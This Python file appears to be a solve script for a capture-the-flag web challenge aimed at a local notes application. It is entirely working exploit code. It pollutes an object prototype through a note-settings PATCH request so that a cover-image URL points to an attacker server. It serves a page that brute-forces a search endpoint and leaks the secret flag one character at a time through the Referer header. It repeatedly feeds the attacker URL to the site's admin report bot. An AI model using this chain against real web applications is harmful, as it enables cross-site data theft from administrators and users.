import json, re, secrets, string, threading, time
import http.server, http.cookiejar, urllib.parse, urllib.request

TARGET = "http://localhost:3000"
ATTACKER = "http://host.docker.internal:8000"
LISTEN = 8000

CHARSET = '_' + string.ascii_lowercase + string.digits + '}' + string.ascii_uppercase + '!?-@$'
state = {'prefix': 'nite{', 'done': False}
lock = threading.Lock()

PAGE = r"""<!doctype html><body><script>
const T=%(t)s, CS=%(cs)s;
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
(async()=>{
  for(;;){
    let st=await(await fetch('/state',{cache:'no-store'})).json();
    if(st.done)break;
    const pre=st.prefix;
    let batches=[],cur=[];
    for(const c of CS){
      const e='"view-hints?q='+encodeURIComponent(pre+c)+'"';
      if(cur.concat([e]).join(', ').length>=250||cur.length>=5){batches.push(cur);cur=[e];}else cur.push(e);
    }
    if(cur.length)batches.push(cur);
    for(const b of batches){
      const w=window.open(T+'/api/x?sr='+encodeURIComponent(b.join(', ')),'_blank');
      await sleep(1500);
      try{w.close();}catch(e){}
      st=await(await fetch('/state',{cache:'no-store'})).json();
      if(st.prefix!==pre||st.done)break;
    }
  }
})();
</script>"""


class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass

    def send(self, code, body, ctype):
        b = body.encode()
        self.send_response(code)
        self.send_header('Content-Type', ctype)
        self.send_header('Content-Length', str(len(b)))
        self.send_header('Cache-Control', 'no-store')
        self.end_headers()
        self.wfile.write(b)

    def do_GET(self):
        p = urllib.parse.urlparse(self.path).path
        if p == '/state':
            with lock:
                self.send(200, json.dumps(state), 'application/json')
        elif p.startswith('/leak'):
            ref = self.headers.get('Referer', '')
            q = urllib.parse.parse_qs(urllib.parse.urlparse(ref).query).get('q', [''])[0]
            with lock:
                if q.startswith(state['prefix']) and len(q) > len(state['prefix']):
                    state['prefix'] = q
                    print('[+]', q, flush=True)
                    if q.endswith('}'):
                        state['done'] = True
            self.send(200, '', 'image/png')
        elif p == '/':
            self.send(200, PAGE % {'t': json.dumps(TARGET), 'cs': json.dumps(CHARSET)}, 'text/html')
        else:
            self.send(404, '', 'text/plain')


def req(op, method, url, data=None, jb=None):
    h = {}
    if jb is not None:
        data = json.dumps(jb).encode(); h['Content-Type'] = 'application/json'
    elif data is not None:
        data = urllib.parse.urlencode(data).encode()
    try:
        r = op.open(urllib.request.Request(url, data=data, method=method, headers=h), timeout=15)
        return r.status, r.geturl(), r.read().decode(errors='replace')
    except urllib.error.HTTPError as e:
        return e.code, url, e.read().decode(errors='replace')


def pollute():
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    req(op, 'POST', TARGET + '/register', {'username': 'miku' + secrets.token_hex(4), 'password': secrets.token_hex(8)})
    _, loc, _ = req(op, 'POST', TARGET + '/notes/new', {'title': 'x', 'content': 'x'})
    m = re.search(r'/note/([0-9a-f-]{36})', loc)
    if not m:
        return print('[!] pollution failed (instance down?)', flush=True)
    req(op, 'PATCH', f'{TARGET}/note/{m.group(1)}/settings',
        jb={'display.constructor.prototype.coverUrl': ATTACKER + '/leak'})
    print('polluted', flush=True)


if __name__ == '__main__':
    srv = http.server.ThreadingHTTPServer(('0.0.0.0', LISTEN), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    pollute()
    op = urllib.request.build_opener()
    while not state['done']:
        try:
            code, _, body = req(op, 'POST', TARGET + '/report', {'url': ATTACKER + '/'})
        except Exception as e:
            print('[!]', e, flush=True); time.sleep(5); continue
        print('[*] report', code, flush=True)
        time.sleep(37 if code == 200 and 'submitted' in body else 5)
    print(' FLAG:', state['prefix'])
